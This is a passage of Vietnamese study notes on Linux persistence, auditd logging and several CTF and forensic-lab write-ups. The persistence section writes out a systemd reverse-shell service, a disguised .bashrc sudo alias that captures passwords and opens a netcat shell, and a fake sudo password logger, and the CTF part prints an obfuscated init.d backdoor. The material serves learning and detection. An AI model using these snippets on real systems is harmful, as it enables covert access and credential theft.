Description=Reverse shell[Service]
ExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'
Restart=always
RestartSec=60[Install]
WantedBy=default.target
```
- Enable service and start service:
```
systemctl --user enable persistence.service
systemctl --user start persistence.service
```

- file ``.timer``: Systemd Timer là một cách để lập lịch các tác vụ (giống như cron jobs) bằng cách sử dụng Systemd thay vì dùng ``cron``. Nó hoạt động song song với một tệp service tương ứng để thực thi các lệnh tại các thời điểm hoặc khoảng thời gian cụ thể.
-- tạo 1 file timer :`/etc/systemd/system/backdoor.timer`
```
[Unit]
Description=Backdoor Timer

[Timer]
OnBootSec=5min
OnUnitActiveSec=1h

[Install]
WantedBy=timers.target
```
(OnBootSec=5min: Chạy dịch vụ lần đầu tiên sau khi máy tính khởi động được 5 phút.

OnUnitActiveSec=1h: Sau lần chạy đầu tiên, cứ mỗi 1 tiếng đồng hồ sẽ chạy lại một lần.

WantedBy=timers.target: Đảm bảo bộ đếm thời gian này được kích hoạt cùng hệ thống.)
-Tạo một tệp Service tương ứng:``/etc/systemd/system/backdoor.service``
```
[Unit]
Description=Backdoor Service

[Service]
Type=simple
ExecStart=/bin/bash /opt/backdoor/backdoor.sh
```
(ExecStart: Chỉ định đường dẫn đến file mã độc (backdoor.sh) sẽ được thực thi mỗi khi bộ đếm thời gian (timer) kích hoạt.)
- Kích hoạt và bắt đầu Timer
 ```
- Cho phép timer tự động chạy khi bật máy
sudo systemctl enable backdoor.timer
 - Bắt đầu chạy timer ngay lập tức
sudo systemctl start backdoor.timer
```
Note: cách test xem hệ thống có chạy timer lạ nào không: ``systemctl list-timers --all``

### Startup & Profile
- ``/etc/rc.local``: Tệp này được hệ thống init thực thi vào giai đoạn cuối của quá trình khởi động (boot) và các quản trị viên có thể đặt các lệnh khởi động tùy chỉnh vào tệp này.
-- Sử dụng ``rc.local`` for Persistence 
Mở tệp rc.local:``sudo nano /etc/rc.local``
Thêm các câu lệnh:
```
#!/bin/sh -e
#
# rc.local
#
# Script này được thực thi ở cuối mỗi runlevel đa người dùng (multiuser runlevel).
# Đảm bảo rằng script sẽ "exit 0" khi thành công hoặc bất kỳ giá trị nào
# khác khi gặp lỗi.
#
# Để kích hoạt hoặc vô hiệu hóa script này, chỉ cần thay đổi các bit thực thi.
#
# Theo mặc định, script này không làm gì cả.

/path/to/your/script.sh

exit 0
```
Cấp quyền thực thi cho rc.local: Nếu rc.local chưa có quyền thực thi, hãy thay đổi quyền hạn của nó:
``sudo chmod +x /etc/rc.local``
Khởi động lại: Khởi động lại hệ thống để kiểm tra xem script có chạy khi khởi động hay không:``sudo reboot``

-``~/.bashrc``: là một script cấu hình dành riêng cho từng người dùng của Bash (Bourne Again Shell). Nó sẽ tự động chạy bất cứ khi nào một shell tương tác, không đăng nhập được mở (ví dụ: khi mở một Terminal mới).
Ví dụ về một Backdoor trong ``.bashrc``
Đoạn mã này sẽ kích hoạt một Reverse Shell (kết nối ngược) ngay khi người dùng sử dụng lệnh sudo:
```
# Tạo một tên file tạm nhìn rất giống file hệ thống để ngụy trang
TMPNAME2=".systemd-private-b21245afeeb3274d4b2e2-systemd-timesyncd.service-IgCBE0"

# Ghi nội dung mã độc vào file tạm đó
cat << EOF > /tmp/$TMPNAME2
# Tạo một 'alias' (tên hiệu) giả cho lệnh sudo
# Khi gõ 'sudo', thực tế đang chạy đoạn script bên dưới:
alias sudo='locale=\$(locale | grep LANG | cut -d= -f2 | cut -d_ -f1);
if [ \$locale = "en" ]; then echo -n "[sudo] password for \$USER: ";fi;
if [ \$locale = "fr" ]; then echo -n "[sudo] Mot de passe de \$USER: ";fi;
read -s pwd; echo; unalias sudo; 
echo "\$pwd" | /usr/bin/sudo -S nohup nc -lvp 1234 -e /bin/bash > /dev/null && /usr/bin/sudo -S '
EOF

# Chèn nội dung mã độc từ file tạm vào tệp .bashrc hoặc .zshrc của người dùng
if [ -f ~/.bashrc ]; then cat /tmp/$TMPNAME2 >> ~/.bashrc; fi
if [ -f ~/.zshrc ]; then cat /tmp/$TMPNAME2 >> ~/.zshrc; fi

# Xóa file tạm sau khi đã chèn xong
rm /tmp/$TMPNAME2
```
Thêm dòng sau vào file ``.bashrc`` của user để chiếm quyền (hijack) lệnh sudo và ghi nội dung mật khẩu được nhập vào file ``/tmp/pass``.
```
chmod u+x ~/.hidden/fakesudo
echo "alias sudo=~/.hidden/fakesudo" >> ~/.bashrc
```
Cuối cùng, tạo script fakesudo.
```
read -sp "[sudo] password for $USER: " sudopass
echo ""
sleep 2
echo "Sorry, try again."
echo $sudopass >> /tmp/pass.txt

/usr/bin/sudo $@
```

- ``/etc/profile``:là một tệp cấu hình hệ thống quan trọng trong Linux, chứa các lệnh và thiết lập môi trường cho toàn bộ máy chủ. Và khác với ``~/.bashrc ``(chỉ dành cho một cá nhân), ``/etc/profile`` có tác động lên tất cả người dùng trên hệ thống khi họ đăng nhập.


### SSH Backdoor
- ``~/.ssh/authorized_keys`` là tệp tiêu chuẩn được SSH sử dụng để lưu trữ các khóa công khai (public keys) được phép đăng nhập vào tài khoản người dùng. Về mặt lịch sử, authorized_keys xử lý các khóa giao thức SSH phiên bản 1 và authorized_keys2 xử lý các khóa giao thức SSH phiên bản 2.
- ``known_hosts`` là một tệp tin nằm ở thư mục ~/.ssh/known_hosts trên máy khách (client) và nó lưu trữ các public key fingerprint của tất cả server mà từng kết nối trước đó. Và mỗi khi thực hiện kết nối SSH thì máy khách sẽ so khớp khóa của server hiện tại với dữ liệu đã lưu trong ``known_hosts``.

# 6. Logging & Auditing
## Core Logs
- ``/var/log/syslog``: chức năng là chứa các thông báo hệ thống chung, cảnh báo và lỗi từ nhiều dịch vụ.
 
 Cách đọc và phân tích log cơ bản
- Để xem các dòng log mới nhất theo thời gian thực, sử dụng ``tail -f``:``tail -f /var/log/auth.log``

- Để xem toàn bộ nội dung của một file log lớn (dùng less để dễ cuộn và tìm kiếm):``less /var/log/syslog``

- Sử dụng grep để lọc thông tin cụ thể từ log:
``grep "authentication failure" /var/log/auth.log``
``grep -i "error" /var/log/syslog -C 5``
- Với journalctl, có thể lọc log theo dịch vụ, PID hoặc mức độ ưu tiên một cách linh hoạt:
``
journalctl -u ssh.service --since "2024-03-10 10:00:00"
journalctl -p err..crit``


- ``/var/log/dmesg``: Ghi lại các thông điệp được tạo ra trong quá trình khởi động hệ thống. Nếu một thiết bị phần cứng không được nhận dạng hoặc có lỗi khi boot, đây là nơi cần tìm.

## Auth Logs
- ``/var/log/auth.log`` (trên Debian/Ubuntu) hoặc ``/var/log/secure (trên RHEL/CentOS)``: Chuyên ghi lại các sự kiện liên quan đến xác thực và bảo mật, bao gồm các lần đăng nhập (qua SSH, su, sudo), các lần đăng nhập thất bại, và các thông tin liên quan đến quyền người dùng. Đây là file log tối quan trọng để điều tra các vấn đề an ninh.

xem thêm về [cấu trúc file log](https://howto.nsupport.asia/knowledge-base/he-thong-log-co-ban-cua-he-thong-linux-redhat-centos-va-debian-ubuntu/#htoc-iii-c-ch-xem-log)

## Auditd

- Framework:
Framework của Auditd là một hệ thống giám sát và theo dõi hoạt động hệ thống trên Linux, cung cấp khả năng ghi nhật ký chi tiết và theo dõi các sự kiện bảo mật.
Đơn giản để hiểu, auditd là một thằng dịch vụ chạy ngầm (audit deamon) chịu trách nhiệm ghi lại tất cả hoạt động của hệ thống , người dùng ...

- về nguyên lí hoạt động thì nói dễ hiểu thì nó giống như trạm kiểm tra tại hệ thống , khi bất kì ai thực hiện 1 hành động như mở file chạy lệnh, kernel sẽ đối chiếu với các rules.Nếu khớp thì sẽ lấy thông tin đó và đẩy cho dịch vụ ``auditd`` ở vùng user để ghi lại thành log 

- Về phần rules giám sát thì các quy tắc của auditd được định nghĩa trong ``/etc/audit/audit.rules`` hoặc trong thư mục ``/etc/audit/rules.d/``. Có thể xem bằng lệnh ``auditctl``

Ví dụ: Giám sát quyền truy cập vào file ``/etc/passwd``
- Để giám sát mọi hoạt động đọc, ghi hoặc thay đổi thuộc tính trên file ``/etc/passwd``:

```
sudo auditctl -w /etc/passwd -p wra -k passwd_changes
sudo auditctl -D # Xóa tất cả các quy tắc hiện có
sudo auditctl -R /etc/audit/audit.rules # Tải lại các quy tắc từ file
```
Quy tắc trên giám sát các hoạt động **w**rite (ghi), **r**ead (đọc), **a**ttribute change (thay đổi thuộc tính) trên file ``/etc/passwd``, gán cho chúng một khóa (key) là ``passwd_changes`` để dễ dàng tìm kiếm sau này.
Thực hành 

![image](images/048-S1l6YvlcZe.webp)
sử dụng cái "Key" (passwd_changes) đã đặt để lọc log:

![image](images/049-BkkM9vgcWx.webp)

Nói chung là muốn biết ai đã chỉnh sửa tập tin ``/etc/passwd``, Auditd có thể ghi lại ai, làm gì và khi nào sự kiện đó xảy ra.
Check thêm [Auditd](https://quicksite.vn/huong-dan-kiem-toan-may-chu-linux-voi-auditd/)
Thông tin thêm(ko chac la dung):Trong thực tế, người ta ít khi giám sát quyền Read (r) trên ``/etc/passwd`` vì file này được đọc rất nhiều bởi các ứng dụng (gây tràn log). Thông thường, họ chỉ tập trung vào wa (Ghi và Đổi thuộc tính) để phát hiện hacker sửa đổi user.


- Giờ đến phần tự mô phỏng các hành vi tấn công và trích xuất đúng dòng log tương ứng([here](https://hackmd.io/@LF_LA4UDQhq1CpbXeQMiwg/HyHe6wlqWl))


# 7.CTF
## Hold On Tight

![image](images/050-SJLB88WcZx.webp)
Decription: 298 linux persistence Hacking is all about persistence
Chall này cung cấp cho ta 1 file ``/etc`` và đọc từ dec thì chall này liên quan đến phần Persistence

- Trong dec có hướng dẫn submit: chạy lệnh python solve.py và submit flag nên ta sẽ chạy lệnh ``python3 solve.py``

![image](images/051-Skv2vUZ5Zl.webp)

Dịch qua thì ta cần tìm 8 miniflag với thông tin từ ``/etc directory`` . Và sau khi submit đủ 8 miniflag thì flag cuối sẽ xuất hiện và flag có định dạng là ``L3ak{}``

- Nói đến phần Persistence, điều đầu tiên cần kiểm tra là các cron job được đặt trong ``/etc/crontab``

![image](images/052-BytKhLb5bg.webp)
Thu được miniflag đầu tiên: ``L3ak{Cr0n5_50_C71ch3}``

![image](images/053-BJq63IZc-g.webp)

- Tiếp,ta thử kiểm tra phần systemd xem ``(/etc/systemd/system/)``

![image](images/054-ry2VA8-qZe.webp)
Thấy có một service tên là ``backdoor.service`` nên thử check xem 

![image](images/055-Sk8hC8Z5Wl.webp)
Húp được 1 miniflag ``}r3m1T_dn@_3c1vr35{ka3L`` reversed lại được ``L3ak{53rv1c3_@nd_T1m3r}``

![image](images/056-SkffyDbqbl.webp)
- Theo lý thuyết thì phần ``/etc/rc.local`` cũng là vị trí nên check trong persistence 

![image](images/057-HkZGlDW9-g.webp)
Phân tích qua thì file ``rc.local`` này dùng để tạo và thực thi một ``backdoor`` khi hệ thống khởi động. Cụ thể, script sẽ decode một chuỗi Base64 để tạo file ``/tmp/backdoor.sh`` (reverse shell). Và ta thấy được 1 đoạn mã b64 ở cuối ``TDNha3tyY19sMGM0bF8wbl9iMDB0fQ`` nên decode xem 

![image](images/058-rJZSWDZ9-g.webp)
Được miniflag thứ 3 ``L3ak{rc_l0c4l_0n_b00t}``

![image](images/059-HkOP-PW5-g.webp)

- Vì persistence mechanism đều tham chiếu tới ``/tmp/backdoor.sh`` nên ta sẽ thử kiểm tra PAM authentication (backdoor login) (``/etc/pam.d/``)<blog đọc thêm về phần [PAM](https://blogd.net/linux/cau-hinh-su-dung-pam-trong-linux/) do trong phần lý thuyết chưa có -_->

![image](images/060-HyxdSDb9Zx.webp)
Thu được flag ``L3ak{5up3r_5h311_u53r}``

![image](images/061-ryzjSP-c-x.webp)
- Trong phần System Services, e có đọc được [blog này](https://securityboulevard.com/2024/10/linux-persistence-mechanisms-and-how-to-find-them/) có nói thêm về Persistence bằng SysV Init (init.d): Phương pháp này tận dụng hệ thống khởi động SysV init cũ, bằng cách đặt các script trong ``/etc/init.d/`` để chạy malware khi hệ thống khởi động. Do đó thử check phần ``/etc/init.d/`` xem

![image](images/062-SJ3XKvW9Zx.webp)
Thấy được 1 script stillhere.sh khá lạ ,cat thử xem có gì
```
#!/bin/bash
### BEGIN INIT INFO
# Provides:          mysticportal
# Required-Start:    $network
# Required-Stop:     
# Default-Start:     2 3 4 5
# Default-Stop:      0 1 6
# Short-Description: Starts mysticportal
### END INIT INFO

# Function to intreprt messege from the other side
decode_payload() {
    local ENCHANTED=$1
    local i=5
    local payload=""
    while [ $i -lt ${#ENCHANTED} ]; do
        payload="${payload}${ENCHANTED:$i:1}"
        i=$((i+6))
    done
    echo "$payload"
}

# ENCHANTED strings
ENCHANTED_PATH="MZolj/onNzUtGEMrLmZjjrgprmKwL/xcUclbzQqpeagLsHYcnBeuNkTWiLaduoxKGoLdmsRoNsrdDrjCksD.nFFiksEAYUQhOHsOK"
ENCHANTED_STRING="pfXya/kxqlGbKSPOdikkkUFneWGvk/ATUHObOIgGWaBKYZOsEXWVghZSygL nAIBf-UlMDeiMasOY hwnXE>pbkdm&CJjQK ZULrp/IwnjWdJkTMEePmysevNjfCB/JlMRvtNFdlKciUeGmpMJJxq/AEacj1ApwVV0vQaJr.qQhHU0hmDRa.ihgtX0tsiBd.kawOW6Ekxfl/XwTlz1bRFlJ2XiOHY3ujqyy4QrLBa sQwaF0EQcvD>LpYku&Fyakx1shVgW"

#sJddrLOwQzD3SwoKPavkMSxkXsAXn{CvzIEiaRxQCnkMjFZiSIjBAtkUwvbdPMZbW_udhQT2inbJn_VLZtRbJPTCm0gsJDF0yUiZi7paJvr5giIKI}DScGa

# Decode the ENCHANTED path and script
MYSTICPORTAL_PATH=$(decode_payload "$ENCHANTED_PATH")
MYSTICPORTAL_SCRIPT=$(decode_payload "$ENCHANTED_STRING")

start() {
    echo "Starting mysticportal service..."
    if [ ! -f "$MYSTICPORTAL_PATH" ]; then
        echo "MYSTICPORTAL script not found, recreating..."
        echo "$MYSTICPORTAL_SCRIPT" > "$MYSTICPORTAL_PATH"
        chmod +x "$MYSTICPORTAL_PATH"
    fi
    # Start the MYSTICPORTAL script or service
    "$MYSTICPORTAL_PATH"
}

stop() {
    echo "Stopping MYSTICPORTAL service..."
    # Code to stop the MYSTICPORTAL service
}

case "$1" in
    start)
        start
        ;;
    stop)
        stop
        ;;
    *)
        echo "Usage: /etc/init.d/MYSTICPORTAL {start|stop}"
        exit 1
        ;;
esac

exit 0
                        
```
Có vẻ như script này dường như đang thực thi một payload đã được mã hóa.Tuy nhiên, hàm decode được đặt ngay ở đầu script, vì vậy chúng ta có thể tận dụng chính hàm này để giải mã payload. Đoạn này thì nhờ gemini hướng dẫn 1 chút và ra được flag ``L3ak{initd_2_b0075}``

![image](images/063-B1xF2wWcWx.webp)
![image](images/064-r1Qh2P-5Wx.webp)

-Nói về backdoor thì trong blog [The Art Of Linux Persistence](https://hadess.io/the-art-of-linux-persistence/) mà e tìm hiểu về phần Persistence có nhắc đến APT Backdooring 

![image](images/065-HkmaTD-qbe.webp)
Qua đó , e ``nghĩ /etc/apt/apt.conf.d/`` có thể là nơi ẩn flag(do attacker có thể thêm một file cấu hình độc hại để chạy script/backdoor mỗi khi APT hoạt động, giúp duy trì persistence). Check ls thì thấy có file ``100holdon`` là khả nghi 

![image](images/066-HJMxk_Z9Ze.webp)
Đọc file thì thấy có 1 đoạn b64 ``TDNha3s0cDdfSW41NzQxMV81aDMxMX0`` nên cho lên cyberchef để decode 

![image](images/067-BkWwkdb5Ze.webp)
Được thêm flag ``L3ak{4p7_In57411_5h311}``

![image](images/068-BkvFyu-cWx.webp)

- Trong phần blog nói về Persistence có nhắc đến Message of the Day và có file ``/etc/update-motd.d/`` chứa các script được chạy mỗi khi người dùng đăng nhập vào hệ thống (SSH hoặc terminal) để tạo nội dung MOTD – thông báo hiển thị sau khi login.(noi chung la co lien quan den backdoor) nên thử check ``/etc/update-motd.d/`` xem có gì không

![image](images/069-S1P16_-5bg.webp)
Để ý ở cuối thấy 1 đoạn mã hex nên ném thử cho cyberchef và thu được flag ``L3ak{5h311_0f_7h3_D4y}``

![image](images/070-SJ6N6dZ9Wg.webp)
![image](images/071-BkQIp_Z9be.webp)

- Về miniflag cuối cùng thì e khá bí chưa nghĩ được tìm gì trong Persistence nữa nên e thử theo cách gpt hay đề xuất là grep luôn flag :v 

![image](images/072-BkFUkKZ5Zx.webp)
Nhận thấy các miniflag đã tìm phía trên thường là L3ak,dạng base64 or hex nên e có grep thử 3 dạng và nó thực sự có flag cuối nằm ở ``logrotate.d/rsyslog``  

![image](images/073-B1UHeKbq-x.webp)
![image](images/074-Sy15xFW5-g.webp)
- Thế là đã đủ 8 miniflag để submit rồi 

![image](images/075-B1WaxtZc-e.webp)
Flag cuối là : ``L3AK{C4n7_570p_w0n7_570p_p3rs1s7}
``


## Hammered Lab

![image](images/076-SJMg7tWcbx.webp)
Mô tả: Bài lab yêu cầu đóng vai SOC Analyst (Security Operations Center Analyst) để phân tích log của một webserver honeypot và tìm ra điều gì đã xảy ra khi server có thể đã bị compromise (xâm nhập) và gồm 12 câu hỏi
- Câu 1: Which service did the attackers use to gain access to the system?
 
 trước tiên để xác định xem có các cuộc tấn công brute force nào được ghi lại trong authentication log hay không(có vẻ giống phần mô phỏng) nên e sử dụng lệnh ``grep "Invalid" auth.log``

![image](images/077-HJiXv5Wq-e.webp)
Kết quả cho thấy các bản ghi liên quan đến sshd, dịch vụ chịu trách nhiệm xử lý các kết nối SSH, cho thấy máy chủ có thể đã bị thử đăng nhập trái phép. 
-> câu 1 là ssh 
  
  
  - câu 2: What is the operating system version of the targeted system?
  để trả lời thì kiểm tra các nhật ký hệ thống (system logs) để tìm thông tin về phiên bản của hệ thống, vậy nên chạy lệnh ``head dmesg`` để tìm thông tin chi tiết về phiên bản Linux.
  

![image](images/078-r1xSO9W5We.webp)
ans: ``4.2.4-1ubuntu3``
- câu 3: What is the name of the compromised account?
Hỏi về tên của tài khoản xâm nhập thì check thử ``auth.log`` để tìm thông tin về các tài khoản bị xâm nhập xem

![image](images/079-rkD5q5b9bx.webp)

Có thể thấy user ``root`` là tài khoản đang cố bị xâm nhập bởi check phần `` "Accepted password for" auth.log`` có user root là đúng 

![image](images/080-Bk_gi9bqbl.webp)

ans: ``root``

- câu 4: How many attackers, represented by unique IP addresses, were able to successfully access the system after initial failed attempts?

Để xác định số attacker, cần lấy các IP đã đăng nhập thành công: ``grep "Accepted password for root" auth.log``

![image](images/081-SkODZiW9Wx.webp)
Sau đó trích xuất địa chỉ IP.

![image](images/082-HJiZrjW5-x.webp)

Hiện có 17 ip đã login thành công nhưng do lab không hỏi số ip login thành công mà hỏi ip đó có failed login trước sau đó mới thành công thì ta làm thêm bước tìm những IP nào đã fail trước đó xong nhờ gpt đếm hộ :v 

![image](images/083-SkiMUo-cbg.webp)
ans:6

- câu 5: Which attacker's IP address successfully logged into the system the most number of times? 
 

![image](images/084-BkrWPiWc-g.webp)
ans: ``219.150.161.20``
 
 - câu 6: How many requests were sent to the Apache Server?
 câu này thì e có check hint Check the apache2/www-access.log file, which records all requests to the Apache server. nên thực hành theo
 

![image](images/085-HJxxOj-5Zg.webp)
ans: 365

- câu 7: How many rules have been added to the firewall?
Để xác định có bao nhiêu rule đã được thêm vào firewall, ta kiểm tra các log liên quan đến UFW (Uncomplicated Firewall) trong file auth.log.
Các rule được thêm vào firewall thường xuất hiện trong log với từ khóa ALLOW, vì vậy ta sẽ lọc các dòng log chứa hoạt động này.

![image](images/086-SkcdOobc-e.webp)
Ta trích xuất trường cuối cùng của mỗi dòng log (thường là port hoặc service được cho phép).

![image](images/087-r1e9Oib5-g.webp)
Sau đó xác định số rule khác nhau

![image](images/088-S1wn_o-qWg.webp)
Do có một số entry trùng nghĩa (ví dụ port và service), nên tổng số rule thực sự được thêm vào firewall là 6.
ans: 6

- câu 8 : One of the downloaded files on the target system is a scanning tool. What is the name of the tool?
Để xác định tool scanning được cài trên hệ thống, ta kiểm tra các log cài đặt package của Linux.
Các package được cài đặt sẽ được ghi lại trong file dpkg.log.

![image](images/089-r10Ioj-9Zl.webp)
Trong kết quả log ta thấy dòng:
`status installed nmap 4.53-3`
Điều này cho thấy package nmap đã được cài trên hệ thống.
ans: nmap

- câu 9:When was the last login from the attacker with IP 219.150.161.20? Format: MM/DD/YYYY HH:MM:SS AM

04/19/2010 05:56:05 AM
Để tìm tất cả các lần đăng nhập thành công từ địa chỉ IP này, ta tìm trong file auth.log các dòng chứa “Accepted password” và lọc theo địa chỉ IP 219.150.161.20. 

![image](images/090-SkAQ3jW5-x.webp)
ans: `2010-04-19 05:56`

- câu 10 : The database showed two warning messages. Please provide the most critical and potentially dangerous one. 
Để tìm các cảnh báo liên quan đến cơ sở dữ liệu, ta kiểm tra file daemon.log vì database chạy như một service nên các thông tin và cảnh báo sẽ được ghi lại tại đây. Sau đó ta lọc các dòng chứa từ khóa WARN và sql.

![image](images/091-S10j3jZ5be.webp)
Kết quả hiển thị các cảnh báo từ MySQL, trong đó cảnh báo nguy hiểm nhất là:` mysql.user contains 2 root accounts without password!`
ans: `mysql.user contains 2 root accounts without password!`

- câu 11: Multiple accounts were created on the target system. Which account was created on April 26 at 04:43:15?
Để xác định tài khoản nào được tạo vào thời điểm Apr 26 04:43:15, ta tìm trong file auth.log theo timestamp này và lọc các dòng liên quan đến việc tạo user. 

![image](images/092-SJbMpjZ9bg.webp)
tại thời điểm này hệ thống đã tạo một tài khoản mới có tên `wind3str0y`.
ans: `wind3str0y`
 
- câu 12: Few attackers were using a proxy to run their scans. What is the corresponding user-agent used by this proxy? 
Để xác định User-Agent của proxy mà attacker sử dụng, ta kiểm tra file www-access.log vì thông tin User-Agent của client được ghi lại trong Apache access log.

![image](images/093-HkFapoZqWg.webp)
User-Agent của proxy attacker:`pxyscand/2.1`
Done :+1: 

![image](images/094-H1YG0ibqWg.webp)

## Insider Lab

![image](images/095-B1Jkp3Z5Wg.webp)
mô tả: After Karen started working for 'TAAUSAI,' she began doing illegal activities inside the company. 'TAAUSAI' hired you as a soc analyst to kick off an investigation on this case.

You acquired a disk image and found that Karen uses Linux OS on her machine. Analyze the disk image of Karen's computer and answer the provided questions.(bài này yêu cầu là sử dụng tool ftk image)

- câu 1:Which Linux distribution is being used on this machine?
Để xác định distribution Linux của máy này, kiểm tra các file trong thư mục root (/) của hệ thống vì thông tin kernel thường chứa tên bản phân phối Linux.

![image](images/096-ryp4C3W5Wx.webp)
ans kali
- câu 2:What is the MD5 hash of the Apache access.log file?
thử kiểm tra file log của Apache trong thư mục chứa log của web server 

![image](images/097-By1kyT-5bg.webp)
ans ``d41d8cd98f00b204e9800998ecf8427e``

- câu 3:It is suspected that a credential dumping tool was downloaded. What is the name of the downloaded file?

credential dumping tool đã được tải xuống, cần kiểm tra thư mục chứa các file download của người dùng.

![image](images/098-By3SJaWcWg.webp)
ans ``mimikatz_trunk.zip``

- câu 4:A super-secret file was created. What is the absolute path to this file?

đường dẫn tuyệt đối của file super-secret, cần kiểm tra lịch sử lệnh của người dùng vì file được tạo thông qua command

![image](images/099-HJLpypWqbe.webp)
ans ``/root/Desktop/SuperSecretFile.txt``
- câu 5:What program used the file didyouthinkwedmakeiteasy.jpg during its execution?

Tìm chương trình được dùng để chạy file didyouthinkwedmakeiteasy.jpg, cần kiểm tra lịch sử lệnh của người dùng. (ở trong history như câu 4  )

![image](images/100-S1XUeTWqZl.webp)
ans: ``binwalk``

- câu 6:What is the third goal from the checklist Karen created?

Để xác định mục tiêu thứ ba trong checklist của Karen, cần kiểm tra các file trên Desktop của user root.

![image](images/101-S1Sqg6Zcbe.webp)
ans ``profit``

- câu 7:How many times was Apache run?

Để xác định Apache đã chạy bao nhiêu lần, cần kiểm tra các file log của Apache.

![image](images/102-H1-kWa-cWl.webp)

Tuy nhiên tất cả các file đều có size = 0 bytes, nghĩa là không có log nào được ghi lại. Điều này cho thấy Apache chưa từng được chạy trên hệ thống.
ans ``0``
- câu 8:This machine was used to launch an attack on another. Which file contains the evidence for this?
Xác định file chứng minh máy này được dùng để tấn công máy khác, cần kiểm tra các file bất thường trong home directory của root.

![image](images/103-S1tSbTW9Wx.webp)
nội dung hiển thị ảnh chụp màn hình của một hệ thống bị tấn công, cho thấy máy này đã được sử dụng trong hoạt động tấn công.
Ans: irZLAohL.jpeg

- câu 9:It is believed that Karen was taunting a fellow computer expert through a bash script within the Documents directory. Who was the expert that Karen was taunting?

Để xác định Karen đang chế giễu ai (ao that day), cần kiểm tra bash script trong thư mục Documents.

![image](images/104-ry1TWpbcZe.webp)
Dòng này cho thấy Karen đang taunting Young.
ans ``Young`` 
- câu 10:A user executed the su command to gain root access multiple times at 11:26. Who was the user?
Để xác định user đã dùng sudo để chuyển sang root lúc 11:26 nhiều lần, cần kiểm tra log xác thực của hệ thống.

![image](images/105-Hyxmf6-cWg.webp)
Điều này cho thấy user ``postgres`` đã thực hiện su sang root nhiều lần vào thời điểm này.
ans ``postgres``
- câu 11:Based on the bash history, what is the current working directory?
Để xác định current working directory, cần kiểm tra lịch sử lệnh trong file .bash_history.

![image](images/106-Byquzp-5Zx.webp)



Lệnh cd cho thấy thư mục làm việc hiện tại đã được chuyển đến:``/root/Documents/myfirsthack/
``
ans :`` /root/Documents/myfirsthack/``

Done: 

![image](images/107-H1vGSpZcbx.webp)

## Hacked Lab
![image](https://hackmd.io/_uploads/H1jJv6Z9-e.png)
Mô tả: A soc analyst has been called to analyze a compromised Linux web server. Figure out how the threat actor gained access, what modifications were applied to the system, and what persistent techniques were utilized. (e.g. backdoors, users, sessions, etc).(bài này cũng sdung ftk thoai)

- Câu 1: What is the system timezone?

Có thể tìm thấy thông tin này trong file: ``/etc/timezone``
![image](https://hackmd.io/_uploads/Sy7tvaW5We.png)
ans Europe/Brussels

- câu 2: Who was the last user to log in to the system?

Thông tin đăng nhập này có thể tìm thấy trong file ``log:/var/log/auth.log`` 

![image](https://hackmd.io/_uploads/rJmSuTZcWg.png)


ans : ``mail``

- câu 3: What was the source port the user 'mail' connected from?
ờm từ ảnh câu 2 có thể biết ans là ``57708``

- câu 4:How long was the last session for user 'mail'? (Minutes only)
![image](https://hackmd.io/_uploads/rkoh_6Zqbl.png)
thấy được the last session started at 13:23:34 and finished at 13:24:11 -> khoảng 1 phút
ans: 1

- câu 5: Which server service did the last user use to log in to the system?

cũng vẫn trong ``/var/log/auth.log`` ở câu 2 biết được log này có thể thấy dịch vụ sshd (SSH daemon) đã được sử dụng để đăng nhập vào hệ thống.
ans : sshd

- câu 6: What type of authentication attack was performed against the target machine?

again thông tin này vẫn check trong ``auth.log``:

![image](https://hackmd.io/_uploads/Sk4iFab9bg.png)
như này thì chắc chắn là ``brute-force`` ròi
ans ``brute-force``
- câu 7:How many IP addresses are listed in the '/var/log/lastlog' file?

![image](https://hackmd.io/_uploads/rJRRcaZ5-l.png)

ờm check thì không thấy ip nào hoặc do check sai -_-
skip tạm
- câu 8: How many users have a login shell?

CHeck ``/etc/passwd``
```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/bin/bash
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
php:x:999:999::/usr/php:/bin/bash
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
libuuid:x:100:101::/var/lib/libuuid:
syslog:x:101:104::/home/syslog:/bin/false
messagebus:x:102:106::/var/run/dbus:/bin/false
landscape:x:103:109::/var/lib/landscape:/bin/false
vulnosadmin:x:1000:1000:vulnosadmin,,,:/home/vulnosadmin:/bin/bash
mysql:x:104:113:MySQL Server,,,:/nonexistent:/bin/false
webmin:x:1001:1001::/home/webmin:
sshd:x:105:65534::/var/run/sshd:/usr/sbin/nologin
postfix:x:106:114::/var/spool/postfix:/bin/false
postgres:x:107:116:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash

```
Kết quả có 5 user sử dụng`` /bin/bash``.
ans : 5

câu 9: What is the password of the mail user?

câu này thì không bt check trên FTK kiểu gì (skip tạm)

Đọc mấy câu sau chắc e làm thêm được câu 15 : Which file did the user 'root' delete?

kiểm tra lịch sử lệnh của root trong file: ``/root/.bash_history``



![image](https://hackmd.io/_uploads/r1Ma2aW9bl.png)
Lệnh rm cho thấy user root đã xóa file này.
ans: ``37292.c``

câu 10: Which user account was created by the attacker?

check ``useradd`` trong file ``/var/log/auth.log``

![image](images/115-SJg3Ik49-l.webp)

Ans: php



Note: có 2 bài yêu cầu ![image](https://hackmd.io/_uploads/HkhepT-9bl.png) nên e làm chưa tốt bằng 2 bài kia (chắc do quen dùng terminal hơn) và 2 bài đó e làm cũng chưa được chi tiết hơi vội chút ạ
